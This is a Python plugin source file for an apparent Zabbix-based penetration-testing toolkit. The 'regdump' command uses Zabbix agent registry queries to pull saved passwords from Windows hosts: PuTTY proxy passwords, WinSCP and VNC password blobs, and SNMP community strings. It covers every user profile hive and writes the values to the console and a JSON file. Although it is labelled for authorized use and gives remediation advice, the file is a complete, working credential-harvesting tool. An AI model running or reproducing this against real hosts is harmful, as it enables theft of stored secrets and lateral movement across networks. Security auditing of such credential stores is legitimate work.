# plugins/regdump.py
"""Targeted export of saved passwords stored in the Windows registry via agent.

For AUTHORIZED use only (security engagements / administration of hosts you
manage).  Values are exported exactly as stored; vendor-specific encodings
(WinSCP, VNC blobs) are NOT decoded in this tool — reversibility is reported
as a finding instead.

Requires Zabbix 6.2+ for the registry.* agent keys.  Per-user stores are
scanned both under HKCU and under every profile hive (HKU\\<sid> from
ProfileList).  WiFi profiles are NOT registry-stored on modern
Windows (file-based under %ProgramData%\\Microsoft\\Wlansvc with DPAPI-encrypted
keyMaterial), so they are out of the registry-only scope.
"""
from __future__ import annotations

import json
import re
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path

from plugins._common import execute_temp_item, format_execution_error, parse_bool, parse_int, parse_timeout, worker_executor
from plugins._content_search import split_values
from plugins._registry_common import (
    build_registry_key,
    build_registry_keys_key,
    get_agent_interface,
    is_not_found_error,
    is_unsupported_error,
    parse_keys_result,
    quote,
    resolve_targets,
)

SID_RE = re.compile(r"^S-1-5-21-\d+-\d+-\d+-\d+$", re.IGNORECASE)

TAG_PLAINTEXT = "PLAINTEXT CREDENTIAL"
TAG_VENDOR = "VENDOR-ENCODED PASSWORD"
TAG_COMMUNITY = "SNMP COMMUNITY STRING"
TAG_INVENTORY = "inventory"

STORES = {
    "putty": {
        "title": "PuTTY SSH sessions (saved hosts, usernames, proxy credentials)",
        "roots": [r"HKCU\Software\SimonTatham\PuTTY\Sessions"],
        "user_roots": [r"HKU\{sid}\Software\SimonTatham\PuTTY\Sessions"],
        "session_fanout": True,
        "credential_values": {"ProxyPassword": TAG_PLAINTEXT},
        "recommendation": (
            "PuTTY stores proxy passwords in plaintext. Remove stored proxy "
            "credentials from sessions, use an SSH agent / credential manager "
            "instead of embedded secrets."
        ),
    },
    "winscp": {
        "title": "WinSCP stored sites (hosts, usernames, saved passwords)",
        "roots": [r"HKCU\Software\Martin Prikryl\WinSCP 2\Sessions"],
        "user_roots": [r"HKU\{sid}\Software\Martin Prikryl\WinSCP 2\Sessions"],
        "session_fanout": True,
        "credential_values": {"Password": TAG_VENDOR, "PasswordValue": TAG_VENDOR},
        "recommendation": (
            "WinSCP passwords without a master password are encrypted with a "
            "machine-key and are reversible by any local code. Set a master "
            "password, or avoid saving passwords in sites; the exported blob "
            "is evidence enough for the report."
        ),
    },
    "vnc": {
        "title": "VNC servers: TightVNC, RealVNC (WinVNC4), legacy WinVNC3/UltraVNC",
        "roots": [
            r"HKLM\SOFTWARE\TightVNC\Server",
            r"HKCU\Software\TightVNC\Server",
            r"HKLM\SOFTWARE\RealVNC\WinVNC4",
            r"HKLM\SOFTWARE\ORL\WinVNC3",
            r"HKLM\SOFTWARE\ORL\WinVNC4",
            r"HKCU\Software\ORL\WinVNC3",
            r"HKLM\SOFTWARE\UltraVNC",
        ],
        "user_roots": [r"HKU\{sid}\Software\TightVNC\Server"],
        "session_fanout": False,
        "credential_values": {
            "Password": TAG_VENDOR,
            "PasswordViewOnly": TAG_VENDOR,
            "ControlPassword": TAG_VENDOR,
        },
        "recommendation": (
            "VNC access passwords use weak vendor encryption that is trivially "
            "reversible offline. Rotate the exposed password and enforce "
            "network-level restrictions for VNC ports."
        ),
    },
    "snmp": {
        "title": "SNMP communities (ValidCommunities, PermittedManagers)",
        "roots": [
            r"HKLM\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities",
            r"HKLM\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\PermittedManagers",
        ],
        "user_roots": [],
        "session_fanout": False,
        "credential_values": {},
        "community_root_suffix": "ValidCommunities",
        "recommendation": (
            "SNMP community strings act as passwords. Rotate non-default "
            "communities, remove read-write communities where unused, and "
            "restrict access via PermittedManagers."
        ),
    },
}

STORE_ORDER = ["putty", "winscp", "vnc", "snmp"]


def parse_values_result(raw) -> list[dict]:
    """Parse registry.get[...,values] JSON into normalised rows."""
    if isinstance(raw, str):
        text = raw.strip().lstrip("\ufeff")
        if not text:
            return []
        try:
            raw = json.loads(text)
        except json.JSONDecodeError:
            return []
    if not isinstance(raw, list):
        return []
    rows = []
    for item in raw:
        if not isinstance(item, dict):
            continue
        name = str(item.get("name") or "").strip()
        if not name and not item.get("fullkey"):
            continue
        rows.append({
            "path": str(item.get("fullkey") or "").strip(),
            "name": name or "(Default)",
            "type": str(item.get("type") or ""),
            "data": "" if item.get("data") is None else str(item.get("data")),
        })
    return rows


class Plugin:
    name = "regdump"
    description = "Export saved passwords from Windows registry (PuTTY/WinSCP/VNC/SNMP) for authorized engagements"
    usage = r"""Usage:
  regdump [stores=putty,winscp,vnc,snmp|all] [host=<host1,host2|all>]
          [host_workers=5] [timeout=10] [max_branches=100]
          [output=<file>] [json=yes|no] [debug=yes]

Exports saved passwords exactly as stored on the host. For authorized
engagements and administration of hosts you manage. Vendor-encoded values
are exported as-is and are NOT decoded.

Per-user stores (PuTTY, WinSCP, per-user VNC) are scanned under HKCU and
under every profile hive (HKU\<sid> via ProfileList).

Examples:
  regdump                                     # all stores, selected host
  regdump stores=putty,winscp
  regdump stores=vnc,snmp host=all
  regdump stores=all host=all output=~/dump.json
"""

    OPTION_NAMES = {"stores", "host", "host_workers", "timeout", "max_branches", "output", "json", "debug"}

    def execute(self, args, session):
        request = self._parse_request(args)
        if request is None:
            print(self.usage)
            return

        compat = getattr(session, "compatibility", None) or getattr(
            getattr(session, "client", None), "compatibility", None)
        if not getattr(compat, "supports_registry_items", False):
            print("registry.* agent items require Zabbix 6.2+.")
            return

        targets, skipped = resolve_targets(session, request.hosts, request.debug)
        if not targets:
            print("No hosts selected.")
            return

        print(f"\n[*] Checking {len(targets)} host(s)...")
        print("=" * 78)
        print("WARNING: exports stored credentials (authorized use only)")
        print(f"    Stores: {', '.join(request.stores)}")
        print("=" * 78)

        started = time.monotonic()
        host_results = []
        errors = []

        with ThreadPoolExecutor(max_workers=min(request.host_workers, len(targets))) as pool:
            futures = {
                pool.submit(self._dump_host, session, target, request): target
                for target in targets
            }
            for future in as_completed(futures):
                hostname = futures[future].get("host", "unknown")
                try:
                    result = future.result()
                    host_results.append(result)
                    errors.extend(result["errors"])
                    print(f"[+] {hostname}: stores={result['stores_done']} "
                          f"findings={result['finding_count']} "
                          f"inventory={result['inventory_count']} "
                          f"errors={len(result['errors'])}")
                except Exception as error:
                    message = format_execution_error(error)
                    print(f"[!] {hostname}: {message}")
                    errors.append({"host": hostname, "error": message[:200]})

        self._print_report(host_results, errors, skipped, time.monotonic() - started, request)

    # ------------------------------------------------------------- host work

    def _dump_host(self, session, target, request):
        hostname = target.get("host", "unknown")
        hostid = target.get("hostid", "")
        interface_id = get_agent_interface(session, target, request.debug)
        result = {
            "host": hostname,
            "hostid": hostid,
            "stores_done": [],
            "stores": {},
            "errors": [],
            "finding_count": 0,
            "inventory_count": 0,
        }
        if not interface_id:
            result["errors"].append({"error": "no agent interface"})
            return result

        with worker_executor(session) as executor:
            sids = []
            if request.stores_needs_users:
                sids = self._collect_user_sids(
                    session, executor, hostid, interface_id,
                    request.max_branches, request.debug,
                )[: request.max_branches]

            for store_key in request.stores:
                spec = STORES.get(store_key)
                if not spec:
                    continue
                try:
                    store_result = self._dump_store(
                        session, executor, hostid, interface_id,
                        store_key, spec, sids, request,
                    )
                    if store_result["entries"] or store_result["errors"]:
                        result["stores"][store_key] = store_result
                        result["stores_done"].append(store_key)
                    result["finding_count"] += store_result["finding_count"]
                    result["inventory_count"] += store_result["inventory_count"]
                    result["errors"].extend(
                        dict(error, store=store_key) for error in store_result["errors"]
                    )
                except Exception as error:
                    result["errors"].append({
                        "store": store_key,
                        "error": format_execution_error(error)[:200],
                    })
        return result

    def _query_values(self, session, executor, hostid, interface_id, path, request):
        key = build_registry_key(path)
        raw = execute_temp_item(
            session, executor=executor, hostid=hostid, interfaceid=interface_id,
            key=key, interval=1, timeout=request.timeout + 5,
            item_timeout=request.timeout + 10, debug=request.debug,
        )
        return parse_values_result(raw)

    def _query_keys(self, session, executor, hostid, interface_id, path, request):
        key = build_registry_keys_key(path)
        raw = execute_temp_item(
            session, executor=executor, hostid=hostid, interfaceid=interface_id,
            key=key, interval=1, timeout=request.timeout + 5,
            item_timeout=request.timeout + 10, debug=request.debug,
        )
        return [
            {"path": full, "name": full.rstrip("\\").rsplit("\\", 1)[-1], "type": "key", "data": ""}
            for full in parse_keys_result(raw, request.debug)
        ]

    def _dump_store(self, session, executor, hostid, interface_id, store_key, spec, sids, request):
        entries = []
        errors = []
        paths = []
        for root in spec["roots"]:
            paths.append((root, False))
        for template in spec.get("user_roots", []):
            for sid in sids:
                paths.append((template.format(sid=sid), True))

        for path, is_user in paths:
            try:
                if spec.get("keys_mode"):
                    rows = self._query_keys(session, executor, hostid, interface_id, path, request)
                else:
                    rows = self._query_values(session, executor, hostid, interface_id, path, request)
                if spec.get("session_fanout"):
                    session_paths = self._session_subkeys(
                        session, executor, hostid, interface_id,
                        path, request.max_branches, request.debug,
                    )
                    for sub_path in session_paths:
                        try:
                            rows.extend(self._query_values(
                                session, executor, hostid, interface_id, sub_path, request))
                        except Exception as error:
                            if not is_not_found_error(error):
                                errors.append({"path": sub_path, "error": format_execution_error(error)[:160]})
                entries.extend(self._classify(store_key, spec, rows, path, is_user))
            except Exception as error:
                if is_unsupported_error(error):
                    errors.append({"path": path, "error": "unsupported (not Windows / no registry items)"[:160]})
                elif not is_not_found_error(error):
                    errors.append({"path": path, "error": format_execution_error(error)[:160]})

        # The same physical value can surface more than once: the agent may
        # return duplicate rows for a scanned root (seen in the field with
        # WinSCP sessions), and several scanned roots can overlap. Keep the
        # first hit for every path+name pair so nothing is reported twice.
        seen_entries = set()
        unique_entries = []
        for entry in entries:
            entry_id = (entry["path"].casefold(), entry["name"].casefold())
            if entry_id in seen_entries:
                continue
            seen_entries.add(entry_id)
            unique_entries.append(entry)
        entries = unique_entries

        finding_count = sum(1 for e in entries if e["tag"] not in (TAG_INVENTORY,))
        return {
            "title": spec["title"],
            "entries": entries,
            "errors": errors,
            "finding_count": finding_count,
            "inventory_count": len(entries) - finding_count,
            "recommendation": spec["recommendation"],
        }

    def _session_subkeys(self, session, executor, hostid, interface_id, root, max_branches, debug=False):
        key = build_registry_keys_key(root)
        raw = execute_temp_item(
            session, executor=executor, hostid=hostid, interfaceid=interface_id,
            key=key, interval=1, timeout=30, debug=debug,
        )
        prefix = root.rstrip("\\") + "\\"
        result = []
        for full in parse_keys_result(raw, debug):
            if full.casefold().startswith(prefix.casefold()) and len(result) < max_branches:
                result.append(full)
        return result

    def _collect_user_sids(self, session, executor, hostid, interface_id, max_branches, debug=False):
        profile_root = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList"
        sids, seen = [], set()
        try:
            key = build_registry_keys_key(profile_root)
            raw = execute_temp_item(
                session, executor=executor, hostid=hostid, interfaceid=interface_id,
                key=key, interval=1, timeout=30, debug=debug,
            )
            prefix = profile_root.rstrip("\\") + "\\"
            for full in parse_keys_result(raw, debug):
                sid = full[len(prefix):].split("\\", 1)[0] if full.casefold().startswith(prefix.casefold()) else full.rsplit("\\", 1)[-1]
                if SID_RE.fullmatch(sid) and sid.casefold() not in seen:
                    seen.add(sid.casefold())
                    sids.append(sid)
                if len(sids) >= max_branches:
                    break
        except Exception as error:
            if debug:
                print(f"  [DEBUG] SID collection failed: {error}")
        return sids

    def _classify(self, store_key, spec, rows, path, is_user):
        entries = []
        community_root = spec.get("community_root_suffix", "")
        for row in rows:
            name = row["name"]
            tag = TAG_INVENTORY
            if community_root and path.rstrip("\\").lower().endswith(community_root.lower()):
                tag = TAG_COMMUNITY
            else:
                tag = spec["credential_values"].get(name, TAG_INVENTORY)
                for prefix, prefix_tag in spec.get("prefix_tags", {}).items():
                    if name.upper().startswith(prefix.upper()):
                        tag = prefix_tag
                        break
                if spec.get("keys_tag"):
                    tag = spec["keys_tag"]
            entries.append({
                "path": row["path"] or path,
                "name": name,
                "type": row["type"],
                "data": row["data"][:2048],
                "tag": tag,
                "user_hive": is_user,
            })
        return entries

    # -------------------------------------------------------------- reporting

    def _print_report(self, host_results, errors, skipped, elapsed, request):
        print()
        print("=" * 78)
        print("REGISTRY CREDENTIAL STORE EXPORT")
        print("=" * 78)
        print(f"\nHosts: {len(host_results)}   Findings: "
              f"{sum(r['finding_count'] for r in host_results)}   "
              f"Inventory rows: {sum(r['inventory_count'] for r in host_results)}   "
              f"Elapsed: {elapsed:.1f}s")
        if skipped:
            print("Skipped: " + "; ".join(f"{s.get('host')}: {s.get('reason')}" for s in skipped))

        payload = {
            "timestamp": datetime.now().isoformat(),
            "tool": "zpt regdump (authorized engagement export; vendor blobs not decoded)",
            "hosts": [],
            "errors": errors,
        }
        for result in host_results:
            host_payload = {"host": result["host"], "stores": {}}
            for store_key, store in result["stores"].items():
                print(f"\n[HOST] {result['host']} - {store['title']}")
                print("-" * 78)
                for entry in store["entries"]:
                    marker = "!" if entry["tag"] not in (TAG_INVENTORY,) else " "
                    user_note = " [user hive]" if entry.get("user_hive") else ""
                    if entry.get("type") == "key":
                        path_display = entry["path"]
                    else:
                        path_display = f"{entry['path']}\\{entry['name']}"
                    value_part = entry["value"] if entry.get("value") else entry["data"][:160]
                    print(f"  {marker} [{entry['tag']}] {path_display}{user_note}")
                    if value_part:
                        print(f"      value: {value_part}")
                for error in store["errors"]:
                    print(f"  - error {error.get('path', '')}: {error.get('error', '')}")
                host_payload["stores"][store_key] = {
                    "title": store["title"],
                    "entries": store["entries"],
                    "recommendation": store["recommendation"],
                }
            payload["hosts"].append(host_payload)

        recs = {}
        for result in host_results:
            for store_key, store in result["stores"].items():
                if store["finding_count"]:
                    recs[store_key] = store["recommendation"]
        if recs:
            print("\nRECOMMENDATIONS")
            print("-" * 78)
            for store_key, text in recs.items():
                print(f"  {store_key}: {text}")

        output = request.output_file or f"regdump_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        path = Path(output).expanduser()
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(payload, indent=2, ensure_ascii=False), encoding="utf-8")
        print(f"\n[+] JSON export: {path.resolve()}")

    # ---------------------------------------------------------------- parsing

    def _parse_request(self, args):
        raw = {}
        for token in args:
            text = str(token)
            if "=" not in text:
                print(f"Unknown argument: {text}")
                return None
            key, value = text.split("=", 1)
            key = key.strip().lower()
            if key not in self.OPTION_NAMES:
                print(f"Unknown option: {key}")
                return None
            raw[key] = value.strip()

        stores_raw = raw.get("stores", "all").strip().lower() or "all"
        if stores_raw == "all":
            stores = tuple(STORE_ORDER)
        else:
            stores = tuple(s.strip().lower() for s in split_values(stores_raw) if s.strip().lower() in STORES)
            unknown = [s for s in split_values(stores_raw) if s.strip().lower() not in STORES]
            if unknown:
                print(f"Unknown store(s): {', '.join(unknown)}; known: {', '.join(STORE_ORDER)}")
                return None
            if not stores:
                print("No stores selected.")
                return None
        stores_needs_users = any(
            STORES[s].get("user_roots") for s in stores
        )

        timeout = parse_timeout(raw.get("timeout", 10), default=10, minimum=5, maximum=30)
        host_workers = parse_int(raw.get("host_workers", 5), "host_workers", 1, 20)
        max_branches = parse_int(raw.get("max_branches", 100), "max_branches", 1, 1000)
        debug = parse_bool(raw["debug"], "debug") if "debug" in raw else None
        if None in (timeout, host_workers, max_branches):
            return None

        return _Request(
            stores=stores,
            stores_needs_users=stores_needs_users,
            hosts=tuple(split_values(raw.get("host", ""))) if raw.get("host") else (),
            host_workers=host_workers,
            timeout=timeout,
            max_branches=max_branches,
            output_file=raw.get("output", "").strip() or None,
            debug=debug,
        )


class _Request:
    def __init__(self, **kwargs):
        self.__dict__.update(kwargs)
